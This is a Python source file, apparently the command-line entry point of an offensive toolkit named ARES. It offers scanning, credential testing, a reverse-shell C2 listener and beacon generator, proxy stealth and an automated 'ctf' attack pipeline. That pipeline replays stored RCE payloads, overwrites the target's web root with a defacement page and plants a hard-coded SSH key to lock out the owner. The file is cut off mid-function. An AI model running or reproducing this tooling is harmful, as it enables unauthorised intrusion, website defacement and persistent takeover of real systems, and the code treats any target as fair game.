#!/usr/bin/env python3
"""ARES - Adversarial Red-Blue Evolution System
Unified CLI for cybersecurity operations.

Usage:
    python3 ares.py <command> [options]

Commands:
    # Target Resolution
    resolve <target>           Resolve IPv4/IPv6/domain with geolocation
    resolve <target> --whois   Include WHOIS lookup

    # Red Team
    recon <target/CIDR>        Network reconnaissance & host discovery
    scan <target> [ports]      Port scan with service fingerprinting
    vulnscan <target>          Vulnerability scanner
    credtest <target>          Test default/weak credentials
    capture [iface] [seconds]  Packet capture & traffic analysis

    # Blue Team
    monitor [seconds]          Network connection monitoring with IDS
    forensics [output_dir]     Full system forensic capture
    harden                     Security hardening audit
    listeners                  Show listening ports & services

    # Simulation
    simulate [ticks]           Run red vs blue AI simulation
    evolve [generations]       Evolve AI agents through training
    dashboard                  Launch web dashboard

    # C2 / Post-Exploitation
    c2 listen [port]           Start C2 listener for reverse shells
    c2 generate <type> <host>  Generate beacon payload (python/bash/powershell/...)
    c2 types                   List available beacon types

    # Advanced Scanning
    fingerprint <target>       Identify CMS, framework, server, WAF
    backscan <target>          Scan for exposed backup/config/secret files
    subdomains <domain>        Enumerate subdomains (DNS brute + cert transparency)
    wafdetect <target>         Detect WAF vendor and test bypass payloads
    sqli <target>              SQL injection detection and exploitation
    zeroday <target>           Zero-day discovery (fuzzing, timing, differential)
    exploitdb update           Pull fresh exploits from NVD/ExploitDB/CISA/GitHub
    exploitdb search <query>   Search live exploit database
    evolve-exploits <target>   Evolve novel exploits via genetic algorithm (RL)
    crashfuzz <target>         Crash fuzzer + restart exploit chain
    metrics                    Show DARPA research metrics report

    # Stealth / Proxy
    proxy fetch                Fetch free SOCKS5 proxies
    proxy status               Show proxy chain status
    proxy stealth              Full stealth setup (fetch + validate + chain)

    # CTF Capture
    ctf <target> [port]        Auto-exploit RCE, plant CURRAHEE flag, own the site

    # Purple vs Red (Defense Validation)
    purple [target] [port] [rounds]   Purple team defends: neural model + WAF + PQC lockout
    purple --scenarios                Offline scenario test only (no target needed)
    pvr    [target] [port] [rounds]   Alias for purple

    # Mission
    mission <target>           Full mission: resolve + scan + vuln + report
"""

from __future__ import annotations
import asyncio
import json
import os
import sys
import time
import urllib.parse

# Add project root to path
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))


def print_banner():
    print("""
\033[91m    ╔═══════════════════════════════════════════════════════╗
    ║                                                       ║
    ║     █████╗ ██████╗ ███████╗███████╗                   ║
    ║    ██╔══██╗██╔══██╗██╔════╝██╔════╝                   ║
    ║    ███████║██████╔╝█████╗  ███████╗                   ║
    ║    ██╔══██║██╔══██╗██╔══╝  ╚════██║                   ║
    ║    ██║  ██║██║  ██║███████╗███████║                   ║
    ║    ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚══════╝                   ║
    ║                                                       ║
    ║\033[0m\033[97m  Adversarial Red-Blue Evolution System  v1.0\033[91m          ║
    ║\033[0m\033[90m  Cybersecurity Operations Platform\033[91m                    ║
    ║                                                       ║
    ╚═══════════════════════════════════════════════════════╝\033[0m
    """)


def print_help():
    print_banner()
    print(__doc__)


async def cmd_resolve(args):
    """Resolve target with geolocation."""
    from tools.resolver import resolve_target
    target = args[0]
    do_whois = "--whois" in args
    result = await resolve_target(target, do_geo=True, do_whois=do_whois)
    print(result.summary())
    return result


async def cmd_recon(args):
    """Network reconnaissance."""
    from tools.red.recon import sweep_network
    target = args[0]
    scan_type = args[1] if len(args) > 1 else "combined"
    result = await sweep_network(target, scan_type=scan_type, concurrency=100)
    print(result.summary())
    return result


async def cmd_scan(args):
    """Port scan with service fingerprinting. Uses Go scanner for speed."""
    import subprocess, json as jsonlib
    target = args[0]
    ports = args[1] if len(args) > 1 else "top100"

    go_scanner = os.path.join(os.path.dirname(__file__), "tools", "go", "portscan_bin")
    if os.path.exists(go_scanner) and ports in ("top100", "top1000", "all"):
        # Use blazing fast Go scanner
        go_args = [go_scanner, target]
        if ports == "all":
            go_args.extend(["--all", "--concurrency", "1000"])
        elif ports == "top1000":
            go_args.extend(["--top", "1000"])
        else:
            go_args.extend(["--top", "100"])
        go_args.append("--banners")

        print(f"  \033[92m[GO SCANNER] Using Go port scanner for maximum speed\033[0m")
        proc = subprocess.run(go_args, capture_output=True, text=True, timeout=120)
        if proc.returncode == 0:
            data = jsonlib.loads(proc.stdout)
            print(f"\n{'='*60}")
            print(f"  ARES PORT SCAN (Go Engine) - {target}")
            print(f"{'='*60}")
            print(f"  IP:       {data['ip']}")
            print(f"  Scanned:  {data['total_scanned']} ports")
            print(f"  Open:     {len(data['open_ports'])} ports")
            print(f"  Duration: {data['duration']}")
            print(f"{'='*60}")
            print(f"  {'PORT':<8} {'SERVICE':<15} {'BANNER'}")
            print(f"  {'-'*50}")
            for p in data['open_ports']:
                print(f"  {p['port']:<8} {p['service']:<15} {p.get('banner', '')[:50]}")
            print(f"{'='*60}\n")
            return data

    # Fallback to Python scanner
    from tools.red.port_scanner import scan_host
    result = await scan_host(target, ports=ports)
    print(result.summary())
    return result


async def cmd_vulnscan(args):
    """Vulnerability scanner."""
    from tools.red.vuln_scanner import vuln_scan
    target = args[0]
    result = await vuln_scan(target)
    print(result.summary())
    return result


async def cmd_credtest(args):
    """Credential testing."""
    from tools.red.credential_tester import test_credentials
    target = args[0]
    result = await test_credentials(target, delay=0.3)
    print(result.summary())
    return result


async def cmd_capture(args):
    """Packet capture."""
    from tools.red.packet_sniffer import quick_capture, summary_report
    iface = args[0] if args else "any"
    duration = int(args[1]) if len(args) > 1 else 15
    print(f"[*] Capturing packets on {iface} for {duration}s...")
    stats = await quick_capture(iface, duration)
    print(summary_report(stats))
    return stats


async def cmd_monitor(args):
    """Network monitoring with IDS."""
    from tools.blue.network_monitor import monitor_connections, alert_summary
    duration = int(args[0]) if args else 30

    def on_alert(alert):
        sev_colors = {"critical": "\033[91m", "high": "\033[93m", "medium": "\033[33m",
                      "low": "\033[36m", "info": "\033[90m"}
        color = sev_colors.get(alert.severity.value, "")
        print(f"  {color}[{alert.severity.value.upper()}]\033[0m {alert.title}")

    print(f"[*] Monitoring network for {duration}s...")
    monitor = await monitor_connections(duration=duration, on_alert=on_alert)
    print(alert_summary(monitor.alerts))
    return monitor


async def cmd_forensics(args):
    """Forensic capture."""
    from tools.blue.forensics import full_forensic_capture
    output_dir = args[0] if args else ""
    print("[*] Running forensic capture...")
    report = await full_forensic_capture(output_dir)
    print(report.summary())
    return report


async def cmd_harden(args):
    """Hardening audit."""
    from tools.blue.hardening import audit_system
    print("[*] Running hardening audit...")
    report = await audit_system()
    print(report.summary())
    return report


async def cmd_listeners(args):
    """Show listening ports."""
    from tools.blue.network_monitor import check_listening_ports
    listeners = await check_listening_ports()
    print(f"\n{'='*60}")
    print(f"  LISTENING SERVICES")
    print(f"{'='*60}")
    for l in sorted(listeners, key=lambda x: x.get("port", 0)):
        proc = l.get("process", "unknown")
        port = l.get("port", "?")
        addr = l.get("address", "*")
        pid = l.get("pid", "")
        print(f"  {port:>6}  {addr:16s}  {proc:20s}  PID:{pid}")
    print(f"{'='*60}\n")
    return listeners


async def cmd_simulate(args):
    """Run simulation."""
    from engine.simulation import SimulationEngine
    ticks = int(args[0]) if args else 100
    engine = SimulationEngine("medium")
    print(f"[*] Running {ticks}-tick simulation...")
    for i in range(ticks):
        events = engine.run_tick()
        for e in events:
            if e.success and e.severity in ("critical", "high"):
                team_color = "\033[91m" if e.team == "red" else "\033[94m"
                print(f"  {team_color}[T{e.tick:03d}][{e.team.upper()}]\033[0m {e.action}: {e.message}")
    summary = engine.get_generation_summary()
    r, b, n = summary["red"], summary["blue"], summary["network"]
    print(f"\n  Red:  {r['score']:+.1f} | Compromised: {r['nodes_compromised']} | Phase: {r['phase']}")
    print(f"  Blue: {b['score']:+.1f} | Detected: {b['attacks_detected']} | Isolated: {b['nodes_isolated']}")
    print(f"  Net:  {n['compromise_rate']*100:.1f}% compromised")
    return summary


async def cmd_evolve(args):
    """Evolve AI agents."""
    from engine.simulation import SimulationEngine
    generations = int(args[0]) if args else 10
    ticks = int(args[1]) if len(args) > 1 else 100
    engine = SimulationEngine("medium")
    print(f"[*] Evolving agents for {generations} generations ({ticks} ticks each)...")
    for g in range(generations):
        result = engine.run_generation(ticks)
        r, b = result["red"], result["blue"]
        bar_r = "#" * int(max(0, r["score"]) / 10)
        bar_b = "#" * int(max(0, b["score"]) / 10)
        print(f"  Gen {g:3d}: \033[91mRed {r['score']:+8.1f} {bar_r}\033[0m | \033[94mBlue {b['score']:+8.1f} {bar_b}\033[0m | Q={r['q_table_size']}")
    return engine.generation_history


async def cmd_dashboard(args):
    """Launch web dashboard."""
    import uvicorn
    from server import app
    print("[*] Launching ARES Dashboard at http://localhost:8000")
    uvicorn.run(app, host="0.0.0.0", port=8000)


async def cmd_mission(args):
    """Full mission: resolve + scan + vuln + report."""
    from tools.resolver import resolve_target
    from tools.red.port_scanner import scan_host
    from tools.red.vuln_scanner import vuln_scan

    target = args[0]
    print_banner()
    print(f"\033[91m  [MISSION] Full assessment of: {target}\033[0m\n")

    # Phase 1: Resolve
    print("\033[93m  [PHASE 1] TARGET RESOLUTION\033[0m")
    resolved = await resolve_target(target, do_geo=True, do_whois=True)
    print(resolved.summary())

    # Get the IP to scan
    scan_ip = resolved.ipv4_addresses[0] if resolved.ipv4_addresses else target

    # Phase 2: Port Scan
    print("\033[93m  [PHASE 2] PORT SCANNING\033[0m")
    scan_result = await scan_host(scan_ip, ports="top100")
    print(scan_result.summary())

    # Phase 3: Vulnerability Scan
    print("\033[93m  [PHASE 3] VULNERABILITY ASSESSMENT\033[0m")
    vuln_result = await vuln_scan(scan_ip, scan_result)
    print(vuln_result.summary())

    # Phase 4: Professional Report with MITRE ATT&CK
    from tools.reporting import build_mission_report
    print("\033[93m  [PHASE 4] GENERATING REPORT\033[0m")

    report = build_mission_report(
        target=target,
        resolution_data=resolved.to_dict(),
        scan_data=scan_result.to_dict(),
        vuln_data=vuln_result.to_dict(),
    )

    # Export both formats
    json_path = f"ares_mission_{target.replace('.', '_')}_{time.strftime('%Y%m%d_%H%M%S')}.json"
    txt_path = json_path.replace(".json", ".txt")
    report.export_json(json_path)
    report_text = report.export_text(txt_path)

    print(report_text)
    print(f"\n  Reports saved:")
    print(f"    JSON: {json_path}")
    print(f"    Text: {txt_path}")
    print()

    return report


async def cmd_c2(args):
    """C2 framework commands."""
    if not args:
        print("  Usage: ares.py c2 <subcommand>")
        print("    listen [port]              Start C2 listener (default: 4443)")
        print("    generate <type> <host> [port]  Generate beacon payload")
        print("    types                      List available beacon types")
        return

    subcmd = args[0]

    if subcmd == "listen":
        from c2.handler import C2Handler
        port = int(args[1]) if len(args) > 1 else 4443
        tls = "--tls" in args
        handler = C2Handler(listen_port=port)

        def on_session(session):
            print(f"\033[92m  [+] NEW SESSION: {session.session_id} from {session.remote_ip}\033[0m")
            print(f"      Host: {session.hostname} | User: {session.username} | OS: {session.os_info[:60]}")

        handler.on_session = on_session
        print(f"\033[91m  [C2] Starting listener on 0.0.0.0:{port} {'(TLS)' if tls else '(TCP)'}\033[0m")
        print(f"  [C2] Waiting for beacons... (Ctrl+C to stop)")
        await handler.start(use_tls=tls)

    elif subcmd == "generate":
        from c2.beacon import BeaconConfig, generate_encoded_beacon, save_beacon
        if len(args) < 3:
            print("  Usage: ares.py c2 generate <type> <callback_host> [port]")
            print("  Types: python, bash, powershell, perl, ruby, php, netcat")
            return

        beacon_type = args[1]
        callback_host = args[2]
        callback_port = int(args[3]) if len(args) > 3 else 4443
        tls = "--tls" in args

        config = BeaconConfig(
            callback_host=callback_host, callback_port=callback_port,
            beacon_type=beacon_type, use_tls=tls,
        )

        result = generate_encoded_beacon(config)
        filepath = save_beacon(config)

        print(f"\033[91m  [BEACON] Generated {beacon_type} beacon\033[0m")
        print(f"  Callback: {callback_host}:{callback_port} {'(TLS)' if tls else '(TCP)'}")
        print(f"  Saved to: {filepath}")
        print(f"\n  === PAYLOAD ===")
        print(result["raw"])

        if result.get("oneliner"):
            print(f"\n  === ONE-LINER ===")
            print(f"  {result['oneliner']}")

    elif subcmd == "types":
        from c2.beacon import list_beacon_types
        print(f"\n  {'TYPE':<12} {'PLATFORMS':<25} {'FEATURES'}")
        print(f"  {'-'*60}")
        for bt in list_beacon_types():
            print(f"  {bt['type']:<12} {bt['platforms']:<25} {bt['features']}")
        print()

    else:
        print(f"  Unknown C2 subcommand: {subcmd}")


async def cmd_fingerprint(args):
    """Fingerprint target technology stack."""
    from tools.red.fingerprint import fingerprint_target
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443
    result = await fingerprint_target(target, port, use_tls)
    print(result.summary())
    return result


async def cmd_backscan(args):
    """Scan for exposed backup/config/secret files."""
    from tools.red.backup_scanner import scan_sensitive_files, backup_scan_summary
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443
    from tools.red.backup_scanner import SENSITIVE_FILES
    print(f"  [*] Scanning {target} for {len(SENSITIVE_FILES)} sensitive file patterns...")
    files = await scan_sensitive_files(target, port, use_tls)
    print(backup_scan_summary(files))
    return files


async def cmd_subdomains(args):
    """Subdomain enumeration."""
    from tools.red.subdomain import enumerate_subdomains, subdomain_summary
    domain = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    print(f"  [*] Enumerating subdomains for {domain}...")
    subs = await enumerate_subdomains(domain)
    print(subdomain_summary(subs, domain))
    return subs


async def cmd_wafdetect(args):
    """WAF detection and bypass."""
    from tools.red.waf_bypass import detect_waf, WAF_BYPASS_PAYLOADS
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443
    print(f"  [*] Detecting WAF on {target}...")
    waf = await detect_waf(target, port, use_tls)
    if waf.detected:
        print(f"\n  \033[93mWAF DETECTED: {waf.vendor.upper()}\033[0m (confidence: {waf.confidence*100:.0f}%)")
        for e in waf.evidence:
            print(f"    {e}")
        print(f"  Bypass payloads available: {len(waf.bypass_payloads)}")
    else:
        print(f"  \033[92mNo WAF detected\033[0m")
    return waf


async def cmd_crashfuzz(args):
    """Crash fuzzer + restart exploiter."""
    if not args:
        print("  Usage: ares.py crashfuzz <target>")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    from tools.red.crash_fuzzer import crash_and_exploit
    print(f"\033[91m  [CRASHFUZZ] Fuzzing {target} for process crashes\033[0m")
    result = await crash_and_exploit(target)
    print(f"\n  Crashes found: {result['crashes_found']}")
    print(f"  Service crashed: {result['service_crashed']}")
    print(f"  Restart detected: {result['restart_detected']}")
    if result['restart_time']:
        print(f"  Restart time: {result['restart_time']:.1f}s")
    if result['post_restart_vulns']:
        print(f"  Post-restart vulns: {result['post_restart_vulns']}")


async def cmd_metrics(args):
    """Show DARPA research metrics and full system report."""
    from engine.darpa_report import print_report as darpa_report
    darpa_report()
    # Also show the capture database metrics
    try:
        from engine.metrics_db import print_report as db_report
        db_report()
    except:
        pass


async def cmd_evolve_exploits(args):
    """Evolve novel exploits via genetic algorithm."""
    if not args:
        print("  Usage: ares.py evolve-exploits <target> [generations]")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    gens = int(args[1]) if len(args) > 1 else 10

    from engine.exploit_evolution import ExploitEvolution
    from tools.red.web_exploit import fuzz_endpoints

    print(f"\033[91m  [EVOLVE] Evolving exploits against {target}\033[0m")
    print(f"  [*] Generations: {gens}")
    print(f"  [*] Discovering endpoints first...")

    # Get endpoints and params
    endpoints = await fuzz_endpoints(target, 80)
    ep_paths = ["/"] + [urllib.parse.urlparse(e.url).path for e in endpoints if e.status_code == 200][:10]
    print(f"  [*] Found {len(ep_paths)} endpoints")

    params = ["id", "cmd", "q", "search", "name", "action", "module", "fn",
              "file", "page", "input", "data", "op", "task", "exec"]

    def progress(msg):
        print(f"  \033[90m{msg}\033[0m")

    evo = ExploitEvolution()
    result = await evo.evolve(target, 80, endpoints=ep_paths, params=params,
                               max_generations=gens, on_progress=progress)

    print(f"\n  Generations: {result['generations_run']}")
    print(f"  Tested: {result['total_tested']} payloads")
    print(f"  Best fitness: {result['best_fitness']:.3f}")
    if result["rce_achieved"]:
        print(f"  \033[91mRCE ACHIEVED via evolved payload!\033[0m")
        print(f"  Payload: {result['best_payload']}")
    if result["interesting_payloads"]:
        print(f"\n  Interesting findings ({len(result['interesting_payloads'])}):")
        for p in result["interesting_payloads"][:5]:
            print(f"    [{p['fitness']:.2f}] {p['dna'][:50]}")

    print(evo.summary())
    return result


async def cmd_exploitdb(args):
    """Live exploit database management."""
    from tools.red.live_exploits import LiveExploitDB
    db = LiveExploitDB()
    if not args or args[0] == "status":
        print(db.summary())
    elif args[0] == "update":
        print("  [*] Pulling exploits from NVD, ExploitDB, GitHub, CISA...")
        new = await db.update_all()
        print(f"  [+] {new} new exploits added")
        print(db.summary())
    elif args[0] == "search" and len(args) > 1:
        query = " ".join(args[1:])
        results = db.search(query)
        print(f"\n  Results for '{query}': {len(results)}")
        for e in results[:20]:
            avail = " [EXPLOIT]" if e.exploit_available else ""
            print(f"  [{e.severity.upper():8s}] {e.cve:20s} {e.title[:50]}{avail}")
    return db


async def cmd_zeroday(args):
    """Zero-day vulnerability discovery."""
    from tools.red.zero_day import zero_day_scan, zero_day_summary
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443
    print(f"  \033[91m[*] Zero-day discovery engine active on {target}\033[0m")
    print(f"  [*] Differential analysis, timing attacks, overflow fuzzing,")
    print(f"  [*] deserialization testing, race conditions...")
    print()
    findings = await zero_day_scan(target, port, use_tls)
    print(zero_day_summary(findings))
    return findings


async def cmd_sqli(args):
    """SQL injection scanner."""
    from tools.red.sqli import scan_for_sqli, sqli_summary
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443
    print(f"  [*] Scanning {target} for SQL injection...")
    results = await scan_for_sqli(target, port, use_tls)
    print(sqli_summary(results))
    return results


async def cmd_proxy(args):
    """Proxy chain management."""
    from tools.proxy_chain import ProxyChain, setup_stealth
    if not args:
        print("  Usage: ares.py proxy <fetch|status|stealth>")
        return

    subcmd = args[0]
    if subcmd == "fetch":
        chain = ProxyChain()
        new = await chain.fetch_free_proxies()
        print(f"  Fetched {len(new)} new proxies ({len(chain.proxies)} total)")
        alive = await chain.validate_all(concurrency=100)
        print(f"  {len(alive)} alive")
        print(chain.summary())

    elif subcmd == "status":
        chain = ProxyChain()
        print(chain.summary())

    elif subcmd == "stealth":
        count = int(args[1]) if len(args) > 1 else 1
        chain = await setup_stealth(count)
        print(chain.summary())

    else:
        print(f"  Unknown proxy subcommand: {subcmd}")


async def cmd_ctf(args):
    """CTF capture — full pipeline: Go tools + AI attack + DQN specialists.

    Phase 1: Go binary blitz (port scan + exploit runner + service check)
    Phase 2: Autonomous AI attack (Claude analysis + specialist techniques)
    Phase 3: Post-exploitation (recon + harvest + exfil + lockout)

    Uses everything ARES has been trained on.
    """
    if not args:
        print("  Usage: ares.py ctf <target> [port]")
        print("  Full pipeline: Go tools + AI autonomous attack + DQN specialists")
        print("  Phase 1: Port scan + web fuzz + service exploit (Go binaries)")
        print("  Phase 2: AI-guided autonomous attack (Claude + trained DQN models)")
        print("  Phase 3: Post-exploitation (recon + harvest + lockout)")
        return

    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    # Handle target:port format
    if ':' in target:
        parts = target.rsplit(':', 1)
        target = parts[0]
        port = int(parts[1])
    else:
        port = int(args[1]) if len(args) > 1 else 80
    use_tls = port == 443

    import time, urllib.request
    total_start = time.time()

    print(f"\033[91m  {'='*60}\033[0m")
    print(f"\033[91m  ARES CTF — FULL PIPELINE ATTACK\033[0m")
    print(f"\033[91m  Target: {target}:{port}\033[0m")
    print(f"\033[91m  {'='*60}\033[0m")
    print()

    captured = False
    rce_chain = ''
    exec_fn = None

    # ══════════════════════════════════════════════════════
    #  PHASE 1: GO BINARY BLITZ (fast scan + known exploits)
    # ══════════════════════════════════════════════════════
    print(f"\033[96m  ▶ PHASE 1: GO BINARY BLITZ\033[0m")
    print(f"  [*] Port scanner (65K ports)")
    print(f"  [*] Exploit runner (1,700+ tests)")
    print(f"  [*] Service exploiter (30+ services)")
    print()

    blitz_result = None
    try:
        from tools.red.blitz import blitz_attack
        blitz_result = await asyncio.wait_for(blitz_attack(target, port, use_tls), timeout=120)

        # Print findings
        for f in blitz_result.get("findings", []):
            sev = f.get("severity", "info").upper()
            color = {"CRITICAL": "\033[91m", "HIGH": "\033[93m", "MEDIUM": "\033[33m"}.get(sev, "\033[90m")
            print(f"  {color}[{sev:8s}]\033[0m {f['title']}")

        for p in blitz_result.get("open_ports", []):
            print(f"  \033[92mPORT\033[0m {p['port']:>5}/{p.get('service', 'unknown'):15s}")

        for svc in blitz_result.get("services", []):
            if svc.get("vuln"):
                rce_mark = " \033[91m[RCE]\033[0m" if svc.get("rce") else ""
                print(f"  \033[93m[{svc.get('severity','').upper():8s}]\033[0m :{svc['port']} {svc['service']} - {svc['vuln']}{rce_mark}")

        if blitz_result.get("captured"):
            captured = True
            rce_chain = f"blitz: {blitz_result.get('exploit_used', 'go_tools')}"
            flag = blitz_result.get("flag", "")
            if flag:
                print(f"\n  \033[92m{'='*60}\033[0m")
                print(f"  \033[92m  ★ FLAG CAPTURED: {flag}\033[0m")
                print(f"  \033[92m{'='*60}\033[0m")
            print(f"\n  \033[92m✓ PHASE 1: CAPTURED via Go blitz!\033[0m")
    except Exception as e:
        print(f"  \033[90m  Go tools unavailable or target unreachable: {str(e)[:60]}\033[0m")
        blitz_result = {"findings": [], "open_ports": [], "services": []}

    # ══════════════════════════════════════════════════════
    #  PHASE 2: AUTONOMOUS AI ATTACK (Claude + DQN specialists)
    #  Runs if blitz didn't capture. Claude uses blitz findings
    #  (open ports, services, vulns) to make smarter decisions.
    # ══════════════════════════════════════════════════════
    if not captured:
        print(f"\n\033[95m  ▶ PHASE 2: ARES RED TEAM ENGINE\033[0m")

        # ── DB FAST PATH ─────────────────────────────────────────────
        # Replay every proven RCE payload from the zero-day DB right now,
        # before crawling or spinning up the evolutionary engine.
        # SQLi chains go first, then cmdi/ssti/deser by fitness.
        # ─────────────────────────────────────────────────────────────
        print(f"  [*] DB fast-path: replaying proven RCE exploits (SQLi first)...")
        try:
            from engine.zero_day_db import ZeroDayDB
            from tools.red.web_exploit import _http_request as _http
            _db = ZeroDayDB()

            _sqli = _db.search(vuln_type='sqli', rce_only=True, min_fitness=0.0, limit=100)
            _sqli += _db.search(vuln_type='sql',  rce_only=True, min_fitness=0.0, limit=50)
            _rest = _db.search(rce_only=True, min_fitness=0.8, limit=300)
            _rest = [r for r in _rest if r['vuln_type'] not in ('sqli', 'sql')]
            _db_records = _sqli + _rest

            # Endpoints from blitz + common attack surfaces
            _eps = list({f['url'].split(target)[-1].split('?')[0]
                         for f in blitz_result.get('findings', [])
                         if f.get('url')} | {
                '/admin', '/admin/', '/login', '/login.php', '/api', '/api/',
                '/ping.php', '/profile.php', '/search.php', '/upload.php',
                '/cmd.php', '/shell.php', '/exec.php', '/debug.php',
                '/',
            })

            _type_params = {
                'sqli':  ['id','q','search','user','username','name','item','order','cat',
                          'page','sort','filter','query','keyword','product','category'],
                'cmdi':  ['cmd','exec','command','host','ping','target','ip','check','run','input','url'],
                'ssti':  ['name','template','msg','message','greeting','title','text','q'],
                'path':  ['file','path','page','include','load','dir','read','doc'],
                'deser': ['data','object','payload','token','session','value'],
            }

            for _rec in _db_records:
                if captured: break
                _raw = urllib.parse.unquote(_rec['payload'])
                _enc = urllib.parse.quote(_raw)
                _vt  = _rec.get('vuln_type', 'cmdi')
                _params = ([_rec.get('param','q')] +
                           _type_params.get(_vt, _type_params['cmdi']))

                for _ep in _eps:
                    if captured: break
                    for _pm in _params[:10]:
                        try:
                            _sep = '&' if '?' in _ep else '?'
                            _url = f'{_ep}{_sep}{_pm}={_enc}'
                            _st, _body, _ = await _http(target, port, _url, timeout=6)
                            if _st == 0 or len(_body) < 5:
                                _pbody = f'{_pm}={_enc}'
                                _st, _body, _ = await _http(
                                    target, port, _ep, method='POST', body=_pbody,
                                    headers={'Content-Type':'application/x-www-form-urlencoded'},
                                    timeout=6)
                            _rce = 'uid=' in _body and 'gid=' in _body
                            _frd = 'root:' in _body and '/bin/' in _body
                            _sqh = any(w in _body.lower() for w in
                                       ['information_schema','table_name','column_name'])
                            if _rce or _frd or _sqh:
                                captured = True
                                rce_chain = f'db:{_vt}: {_raw[:50]} on {_ep}'
                                print(f"\n  \033[92m✓ DB FAST-PATH HIT! {_vt.upper()} on {_ep}?{_pm}=\033[0m")
                                print(f"  \033[92m  Payload: {_raw[:70]}\033[0m")
                                from engine.zero_day_engine import ZeroDayResult
                                import time as _t, base64 as _b64, datetime as _dt
                                exec_fn = ZeroDayResult(
                                    payload=_raw, endpoint=_ep, param=_pm,
                                    vuln_type=_vt, rce=_rce or _frd, fitness=1.0,
                                    mutations_from_parent=['db_replay'],
                                    parent_payload=_raw, generation=0,
                                    discovery_time=_t.time())
                                # Plant flag + replace website
                                print(f"  \033[93m  Planting CURRAHEE flag...\033[0m")
                                _ts2 = _dt.datetime.now(_dt.timezone.utc).strftime('%Y-%m-%d %H:%M:%S UTC')
                                _html2 = f"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>CURRAHEE WAS HERE</title>
<style>*{{margin:0;padding:0;box-sizing:border-box}}body{{background:#0a0e17;color:#2dff6e;font-family:'Courier New',monospace;padding:40px}}h1{{font-size:56px;color:#ff3e3e;text-shadow:0 0 20px #ff3e3e;text-align:center;margin-bottom:8px}}h2{{font-size:22px;color:#ffcc00;text-align:center;margin-bottom:4px}}h3{{font-size:14px;color:#888;text-align:center;margin-bottom:40px;letter-spacing:4px}}.box{{border:1px solid #2dff6e33;padding:24px;margin:20px auto;max-width:800px;background:#0d1420}}.label{{color:#888;font-size:12px;text-transform:uppercase;letter-spacing:2px}}.val{{color:#2dff6e;font-size:15px;word-break:break-all;margin-top:4px;margin-bottom:16px}}.critical{{color:#ff3e3e}}footer{{text-align:center;margin-top:40px;color:#444;font-size:12px}}</style></head><body>
<h1>&#9760; CURRAHEE WAS HERE &#9760;</h1>
<h2>ARES v3.0 &mdash; Adversarial Red-Blue Evolution System</h2>
<h3>101ST AIRBORNE DIVISION &bull; 3 MILES UP &mdash; 3 MILES DOWN</h3>
<div class="box">
  <div class="label">Target</div><div class="val">{target}:{port}</div>
  <div class="label">Vulnerability Class</div><div class="val critical">{_vt.upper()}</div>
  <div class="label">Attack Vector</div><div class="val">{_ep}?{_pm}=</div>
  <div class="label">Winning Payload</div><div class="val">{_raw[:120]}</div>
  <div class="label">Source</div><div class="val">Zero-Day DB Replay</div>
  <div class="label">Timestamp</div><div class="val">{_ts2}</div>
</div>
<footer>ARES CTF Engine &bull; Owned by 101st Airborne &bull; CURRAHEE</footer>
</body></html>"""
                                _b64h = _b64.b64encode(_html2.encode()).decode()
                                from tools.red.web_exploit import _http_request as _http_flag2
                                for _fcmd in [f"echo {_b64h} | base64 -d > /var/www/html/index.html",
                                              "echo ARES_WAS_HERE >> /tmp/captured.log"]:
                                    try:
                                        _fenc = urllib.parse.quote(f'{_raw}\n{_fcmd}')
                                        _fsep2 = '&' if '?' in _ep else '?'
                                        await asyncio.wait_for(
                                            _http_flag2(target, port, f'{_ep}{_fsep2}{_pm}={_fenc}', timeout=5),
                                            timeout=6)
                                        print(f"  \033[92m  [✓] {_fcmd[:60]}\033[0m")
                                    except Exception:
                                        pass

                                # PQC lockout
                                print(f"  \033[91m  ▶ PQC LOCKOUT...\033[0m")
                                try:
                                    from c2.pqc_lockout import PQCLockout
                                    import socket as _sock2
                                    _raw_snap = _raw; _ep_snap = _ep; _pm_snap = _pm
                                    async def _rce_exec2(cmd: str) -> str:
                                        try:
                                            _e2 = urllib.parse.quote(f'{_raw_snap}\n{cmd}')
                                            _s2 = '&' if '?' in _ep_snap else '?'
                                            _, _b2, _ = await asyncio.wait_for(
                                                _http_flag2(target, port, f'{_ep_snap}{_s2}{_pm_snap}={_e2}', timeout=10),
                                                timeout=12)
                                            return _b2
                                        except Exception:
                                            return ''
                                    _ak = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGUR7l+1pstelJUrZV8a6o3WIQ6PE8+Nxc1aZCoiDY1x timastras9@gmail.com'
                                    try:
                                        _aip = _sock2.gethostbyname(_sock2.gethostname())
                                    except Exception:
                                        _aip = ''
                                    _lo = PQCLockout(_rce_exec2, _ak, _aip, host=target)
                                    _lr2 = await _lo.full_lockout()
                                    print(f"  \033[91m  [✓] {'FULLY LOCKED' if _lr2.fully_locked else 'PARTIAL'} — {len(_lr2.phases_completed)}/5 phases\033[0m")
                                except Exception as _le2:
                                    print(f"  \033[90m  Lockout skipped: {str(_le2)[:60]}\033[0m")
                                break
                        except Exception:
                            continue
        except Exception as _e:
            print(f"  \033[90m  DB fast-path error: {str(_e)[:60]}\033[0m")

        if not captured:
            print(f"  [*] 2,615 trained patterns  |  4x async batch probing")
            print(f"  [*] 60+ mutation operators  |  Adaptive genetic algorithm")
            print(f"  [*] Claude AI mutations every 4 generations")
            print(f"  [*] Multi-stage chains: LFI→source→inject→RCE")
            print(f"  [*] YAML deser | Proto pollution | File upload bypass | Auth bypass")
            print()

        try:
            from engine.zero_day_engine import ZeroDayEngine
            from engine.purple_model import PurpleTeam

            # Load purple model for smarter targeting
            try:
                import io, sys as _sys
                old = _sys.stdout; _sys.stdout = io.StringIO()
                purple = PurpleTeam()
